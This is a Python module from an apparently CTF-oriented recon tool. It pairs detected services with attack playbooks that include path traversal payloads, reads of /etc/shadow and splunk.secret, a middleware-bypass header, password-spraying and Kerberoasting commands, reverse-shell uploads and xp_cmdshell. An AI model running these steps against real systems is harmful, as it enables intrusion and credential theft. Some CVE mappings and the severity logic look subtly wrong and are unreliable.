"""Finding-Driven Attack Playbooks for ReconNinja v2.

Provides context-specific attack suggestions based on detected technologies
and services.  Instead of generic advice like "try default credentials",
this module maps each detected dev tool or service to specific exploitation
strategies drawn from real HTB engagement experience.

The playbook database covers the dev tools most commonly encountered on
HTB machines (Gitea, Jupyter, MCP Inspector, Splunk, Grafana, Swagger,
SQLPad, Roundcube, Next.js, Flask/Werkzeug) as well as protocol-specific
attack paths for SMB, LDAP, Kerberos, FTP, SSH, and databases.

Usage:
    This module is called from the engine after Phase 3 to enrich findings
    with attack playbooks.  It examines detected technologies and services
    in the scan state and produces additional findings with actionable
    exploitation commands.
"""

from __future__ import annotations

import logging
from pathlib import Path

from recon_ninja.core.models import (
    Finding,
    ModuleResult,
    ReconConfig,
    ScanState,
    Severity,
)
from recon_ninja.core.utils import module_guard

logger = logging.getLogger(__name__)

MODULE_NAME = "attack_playbooks"

# ---------------------------------------------------------------------------
# Dev Tool Attack Playbook Database
# ---------------------------------------------------------------------------
# Each entry maps a technology name (lowercase) to a playbook dict with:
#   - description: What the tool is and why it's interesting
#   - steps: List of attack steps to try
#   - cves: Known CVEs specific to this tool
#   - severity: Default severity for the playbook finding

DEV_TOOL_PLAYBOOKS: dict[str, dict] = {
    "gitea": {
        "description": "Self-hosted Git service with user registration and repository hosting",
        "steps": [
            "Check if user registration is enabled → /user/sign_up",
            "Browse public repositories anonymously → /explore/repos",
            "Look for credentials in repository source code (env files, config files, .env)",
            "Check for hardcoded secrets in commit history",
            "Check Gitea version → /api/v1/version for CVE-2024-32002 (Git submodule RCE)",
            "Try default credentials: administrator/admin, root/password",
            "Check for API endpoints → /api/v1/swagger",
            "Look for SSH keys in repositories → search for id_rsa, .pem files",
        ],
        "cves": ["CVE-2024-32002"],
        "severity": Severity.HIGH,
    },
    "jupyter notebook": {
        "description": "Interactive code execution environment — code execution by design",
        "steps": [
            "Check if Jupyter is accessible without authentication → /tree",
            "Look for authentication token in URL parameters or page source",
            "Check /api/kernelspecs for available kernels",
            "Create a new notebook and execute system commands: import os; os.popen('id').read()",
            "Search for leaked tokens in process arguments: ps aux | grep jupyter",
            "Try common default tokens: empty, 'token', 'jupyter'",
            "Check for notebooks with stored credentials or API keys",
            "Attempt to read /etc/passwd or /etc/shadow via notebook",
        ],
        "cves": [],
        "severity": Severity.CRITICAL,
    },
    "mcp inspector": {
        "description": "Model Context Protocol development tool — may have unauthenticated RCE",
        "steps": [
            "Identify MCP Inspector version from page content",
            "Check /api/mcp endpoints for unauthenticated access",
            "Test for CVE-2026-23744 (unauthenticated RCE)",
            "Probe /api/mcp/tools for available MCP tools",
            "Check for default credentials or authentication bypass",
            "Examine WebSocket connections for injection opportunities",
        ],
        "cves": ["CVE-2026-23744"],
        "severity": Severity.CRITICAL,
    },
    "splunk": {
        "description": "Enterprise SIEM platform — commonly has path traversal and credential extraction vectors",
        "steps": [
            "Check Splunk version → /en-US/account/login or /en-US/managers/system/server_info",
            "Test for CVE-2024-36991 path traversal → /en-US/account/login?redirect_to=../../../etc/passwd",
            "Extract splunk.secret → /opt/splunk/etc/auth/splunk.secret (if path traversal works)",
            "Use splunksecrets tool to decrypt saved bindDN passwords",
            "Try default credentials: admin/changeme, admin/admin",
            "Check for saved search credentials → /en-US/manager/search/admin/admins",
            "Enumerate Splunk users via REST API → /services/authentication/users",
            "Look for Splunk dashboards containing sensitive data",
        ],
        "cves": ["CVE-2024-36991"],
        "severity": Severity.HIGH,
    },
    "grafana": {
        "description": "Monitoring and observability dashboard — often has auth bypass and data source exposure",
        "steps": [
            "Check Grafana version in page footer or /api/health",
            "Test for CVE-2024-9264 (authenticated RCE via alerting)",
            "Try default credentials: admin/admin",
            "Enumerate data sources → /api/datasources (may contain DB credentials)",
            "Check for publicly accessible dashboards → /api/search",
            "Look for API keys in dashboard JSON models",
            "Test for anonymous access → /api/org",
            "Check for SQLite/MySQL/PostgreSQL data source credentials",
        ],
        "cves": ["CVE-2024-9264"],
        "severity": Severity.HIGH,
    },
    "swagger ui": {
        "description": "API documentation and testing interface — exposes full API surface",
        "steps": [
            "Review all API endpoints documented in the Swagger spec",
            "Test each endpoint for authentication bypass",
            "Look for admin-only endpoints that may be accessible",
            "Check for IDOR vulnerabilities in user/resource endpoints",
            "Test file upload/download endpoints for path traversal",
            "Examine request/response schemas for sensitive data exposure",
            "Use the 'Try it out' feature to test endpoints directly",
            "Download the OpenAPI spec: /swagger.json or /openapi.json",
        ],
        "cves": [],
        "severity": Severity.MEDIUM,
    },
    "openapi": {
        "description": "OpenAPI specification — exposes complete API surface area",
        "steps": [
            "Download and analyze the full API specification",
            "Map all endpoints, parameters, and authentication requirements",
            "Test each endpoint for missing authentication",
            "Look for debug/admin endpoints not visible in the UI",
            "Check for parameter injection in query/path/body parameters",
        ],
        "cves": [],
        "severity": Severity.MEDIUM,
    },
    "sqlpad": {
        "description": "SQL query runner with database connectivity — may expose DB credentials",
        "steps": [
            "Check /api/connection for exposed database connections",
            "Try default credentials: admin/admin",
            "Test for SQL injection in query parameters",
            "Look for stored database credentials in connection configurations",
            "Check if user registration is enabled",
            "Attempt to read local files via SQL functions (LOAD_FILE, COPY, etc.)",
        ],
        "cves": [],
        "severity": Severity.HIGH,
    },
    "roundcube": {
        "description": "Webmail client — PHP deserialization RCE",
        "steps": [
            "Check Roundcube version in page source or /index.php?_task=settings&_action=about",
            "Test for CVE-2025-49113 (PHP deserialization RCE)",
            "Try default credentials or credential stuffing from other found creds",
            "Check email content for credentials, API keys, and internal URLs",
            "Look for password reset functionality",
            "Examine address book for internal email addresses",
        ],
        "cves": ["CVE-2025-49113"],
        "severity": Severity.HIGH,
    },
    "next.js": {
        "description": "React framework — middleware bypass vulnerability",
        "steps": [
            "Check for X-Powered-By: Next.js header or __NEXT_DATA__ in page source",
            "Test for CVE-2025-29927 middleware bypass → add header: x-middleware-subrequest: src/middleware",
            "Access protected routes like /docs, /admin, /api with the bypass header",
            "Look for Local File Inclusion in download/api endpoints",
            "Extract NEXTAUTH_SECRET from .env file (if LFI is found)",
            "Check for exposed .env file → /.env",
            "Look for source maps → /_next/static/ chunks/*.map",
            "Examine __NEXT_DATA__ for sensitive props and API routes",
        ],
        "cves": ["CVE-2025-29927"],
        "severity": Severity.HIGH,
    },
    "werkzeug debugger": {
        "description": "Flask/Werkzeug interactive debugger — enables arbitrary code execution",
        "steps": [
            "If debugger PIN is known or computed, get an interactive Python console",
            "Compute debugger PIN using leaked /proc/net/if_inet6, machine-id, etc.",
            "Execute OS commands: import os; os.popen('id').read()",
            "Read environment variables: import os; dict(os.environ)",
            "Look for hardcoded credentials in the application source code",
            "Check for command injection in application endpoints",
            "Probe for SSTI (Server-Side Template Injection) → {{7*7}}",
        ],
        "cves": [],
        "severity": Severity.CRITICAL,
    },
}

# ---------------------------------------------------------------------------
# Protocol-specific attack playbooks
# ---------------------------------------------------------------------------

PROTOCOL_PLAYBOOKS: dict[str, dict] = {
    "smb": {
        "description": "SMB/CIFS file sharing — common attack vector for credential access and lateral movement",
        "steps": [
            "Try null session → smbclient -L //target/ -N",
            "Try guest access → smbmap -H target -u guest -p ''",
            "Check for writable shares → smbmap -H target -u '' -p ''",
            "Look for credentials in share files (web.config, .env, wp-config.php)",
            "Test for MS17-010 EternalBlue → nmap --script smb-vuln-ms17-010",
            "Use CrackMapExec for password spraying → crackmapexec smb target -u users.txt -p passwords.txt",
            "Check for SMB signing disabled → enables NTLM relay attacks",
            "Try rpcclient null session for user enumeration → rpcclient -U '' target -c enumdomusers",
        ],
        "severity": Severity.HIGH,
    },
    "kerberos": {
        "description": "Kerberos authentication — pre-auth attacks and ticket-based exploitation",
        "steps": [
            "Enumerate users via kerbrute → kerbrute userenum -d domain -t 20 users.txt target",
            "Check for AS-REP roastable accounts → impacket-GetNPUsers domain/ -usersfile users.txt -no-pass",
            "Check for Kerberoastable SPNs → impacket-GetUserSPNs domain/user:pass -request",
            "Try password spraying with common passwords",
            "Look for delegation attacks → impacket-findDelegation domain/user:pass",
            "Check for constrained delegation with protocol transition (S4U2Self+S4U2Proxy)",
        ],
        "severity": Severity.HIGH,
    },
    "ldap": {
        "description": "LDAP directory — AD user enumeration and credential extraction",
        "steps": [
            "Test anonymous bind → ldapsearch -x -H ldap://target -b '' -s base namingContexts",
            "Enumerate users → ldapsearch -x -b 'DC=domain,DC=local' '(objectClass=user)' sAMAccountName",
            "Extract group memberships → ldapsearch -x -b 'DC=domain,DC=local' '(objectClass=group)'",
            "Use windapsearch for structured AD enumeration → windapsearch -m users --dc target",
            "Look for Service Principal Names (SPNs) → ldapsearch for servicePrincipalName attribute",
            "Check for ACL misconfigurations → bloodhound-python -d domain -u user -p pass -ns target",
        ],
        "severity": Severity.HIGH,
    },
    "ftp": {
        "description": "FTP file transfer — anonymous access and credential hunting",
        "steps": [
            "Try anonymous login → ftp target (anonymous/anonymous)",
            "Check for known vulnerable versions (vsftpd 2.3.4 backdoor)",
            "Upload a reverse shell if write access is available",
            "Look for configuration files, credentials, and SSH keys",
            "Check for .bash_history, .env, wp-config.php in accessible directories",
        ],
        "severity": Severity.MEDIUM,
    },
    "database": {
        "description": "Database service — credential brute-force and data extraction",
        "steps": [
            "Try default/empty credentials for MySQL (root:''), MSSQL (sa:''), PostgreSQL (postgres:'')",
            "For Redis → redis-cli -h target ping (unauthenticated access check)",
            "For MongoDB → try connecting without auth, check for 'show dbs'",
            "Extract credentials from database tables (users, accounts, logins)",
            "Check for database users with file write permissions (INTO OUTFILE)",
            "For MSSQL → try xp_cmdshell for command execution",
        ],
        "severity": Severity.HIGH,
    },
}

# ---------------------------------------------------------------------------
# Main module entry point
# ---------------------------------------------------------------------------


@module_guard()
async def run_attack_playbooks_module(
    target: str,
    state: ScanState,
    config: ReconConfig,
    output_dir: Path,
) -> ModuleResult:
    """Generate context-specific attack playbooks based on detected technologies.

    Examines the scan state for detected technologies (from web_tech) and
    services (from nmap/service modules), then generates actionable attack
    playbooks for each.  Unlike generic "try default credentials" advice,
    these playbooks provide specific commands, CVE references, and
    exploitation strategies for each detected tool.

    Args:
        target: The primary target IP or hostname.
        state: Current scan state with discovered services and techs.
        config: Scan configuration.
        output_dir: Directory for module output files.

    Returns:
        ModuleResult with attack playbook findings.
    """
    import time as _time
    start_time = _time.monotonic()
    findings: list[Finding] = []

    # Track which playbooks we've already generated (avoid duplicates)
    generated_playbooks: set[str] = set()

    # ------------------------------------------------------------------
    # 1. Dev tool playbooks from detected technologies
    # ------------------------------------------------------------------
    for tech in state.detected_techs:
        tech_name_lower = tech.name.lower()

        # Find matching playbook
        matching_key: str | None = None
        for playbook_key in DEV_TOOL_PLAYBOOKS:
            # Match by exact name or by playbook key being a substring
            if playbook_key == tech_name_lower or playbook_key in tech_name_lower:
                matching_key = playbook_key
                break

        if matching_key and matching_key not in generated_playbooks:
            generated_playbooks.add(matching_key)
            playbook = DEV_TOOL_PLAYBOOKS[matching_key]

            # Build attack steps as suggested_commands
            suggested_cmds = playbook["steps"]

            # Build CVE list
            cve_list = playbook.get("cves", [])
            # Also include CVEs from the TechInfo if available
            if tech.cves:
                cve_list = list(set(cve_list + tech.cves))

            # Determine severity: use playbook severity, upgrade if tech is known vulnerable
            severity = playbook.get("severity", Severity.MEDIUM)
            if tech.is_vulnerable and severity.rank > Severity.HIGH.rank:
                severity = Severity.HIGH

            # Build description with CVE references
            desc = playbook["description"]
            if cve_list:
                desc += f" Known CVEs: {', '.join(cve_list)}"

            # Build evidence
            evidence_parts = [f"Technology: {tech.name}"]
            if tech.version:
                evidence_parts.append(f"Version: {tech.version}")
            if tech.port:
                evidence_parts.append(f"Port: {tech.port}")
            if cve_list:
                evidence_parts.append(f"CVEs: {', '.join(cve_list)}")

            findings.append(Finding(
                severity=severity,
                title=f"Attack Playbook: {tech.name}",
                description=desc,
                module=MODULE_NAME,
                evidence=" | ".join(evidence_parts),
                cve=cve_list[0] if cve_list else None,
                suggested_commands=suggested_cmds,
            ))

    # ------------------------------------------------------------------
    # 2. Protocol-specific playbooks from detected services
    # ------------------------------------------------------------------
    for port, svc in state.services.items():
        service_lower = svc.service.lower()
        product_lower = svc.product.lower() if svc.product else ""

        # Determine which protocol playbook applies
        matching_protocol: str | None = None
        if "microsoft-ds" in service_lower or "smb" in service_lower or port in (139, 445):
            matching_protocol = "smb"
        elif "kerberos" in service_lower or port == 88:
            matching_protocol = "kerberos"
        elif "ldap" in service_lower or port in (389, 636):
            matching_protocol = "ldap"
        elif "ftp" in service_lower or port == 21:
            matching_protocol = "ftp"
        elif port in (3306, 1433, 5432, 6379, 27017, 1521):
            matching_protocol = "database"

        if matching_protocol and matching_protocol not in generated_playbooks:
            generated_playbooks.add(matching_protocol)
            playbook = PROTOCOL_PLAYBOOKS[matching_protocol]

            findings.append(Finding(
                severity=playbook.get("severity", Severity.MEDIUM),
                title=f"Attack Playbook: {matching_protocol.upper()} on port {port}",
                description=playbook["description"],
                module=MODULE_NAME,
                evidence=f"Service: {svc.service} | Product: {svc.product} | Port: {port}",
                suggested_commands=playbook["steps"],
            ))

    # ------------------------------------------------------------------
    # 3. Cross-reference playbooks — credential reuse hints
    # ------------------------------------------------------------------
    # If we found credentials AND services that accept credentials,
    # generate a credential reuse playbook
    has_creds = any("credential" in f.title.lower() or "password" in f.title.lower()
                    or "leaked" in f.title.lower() for f in state.all_findings)
    has_auth_services = any(
        port in (22, 21, 80, 443, 3306, 1433, 5432, 5985, 5986, 8080)
        for port in state.open_ports
    )

    if has_creds and has_auth_services:
        cred_services = []
        if 22 in state.open_ports:
            cred_services.append("SSH (22)")
        if 5985 in state.open_ports or 5986 in state.open_ports:
            cred_services.append("WinRM (5985/5986)")
        if 3306 in state.open_ports:
            cred_services.append("MySQL (3306)")
        if 1433 in state.open_ports:
            cred_services.append("MSSQL (1433)")
        if 21 in state.open_ports:
            cred_services.append("FTP (21)")
        if 80 in state.open_ports or 443 in state.open_ports:
            cred_services.append("Web login (80/443)")

        findings.append(Finding(
            severity=Severity.HIGH,
            title="Attack Playbook: Credential Reuse",
            description=(
                "Discovered credentials should be tested against all services "
                "that accept authentication. Password reuse is extremely common "
                f"on HTB machines. Available services: {', '.join(cred_services)}"
            ),
            module=MODULE_NAME,
            evidence=f"Found credentials + auth services: {', '.join(cred_services)}",
            suggested_commands=[
                f"ssh {state.target} -l <user>  # Try found SSH credentials",
                f"crackmapexec ssh {state.target} -u users.txt -p passwords.txt  # SSH password spraying",
                f"crackmapexec smb {state.target} -u users.txt -p passwords.txt  # SMB password spraying",
                f"evil-winrm -i {state.target} -u <user> -p <password>  # WinRM with found creds",
                "# Always try found credentials against EVERY service — password reuse is the #1 attack path",
            ],
        ))

    logger.info(
        "[%s] Generated %d attack playbooks",
        MODULE_NAME, len(findings),
    )

    return ModuleResult(
        module_name=MODULE_NAME,
        status="done",
        findings=findings,
        raw_output=f"Generated {len(findings)} attack playbooks",
        output_file=output_dir,
        duration_seconds=_time.monotonic() - start_time,
    )
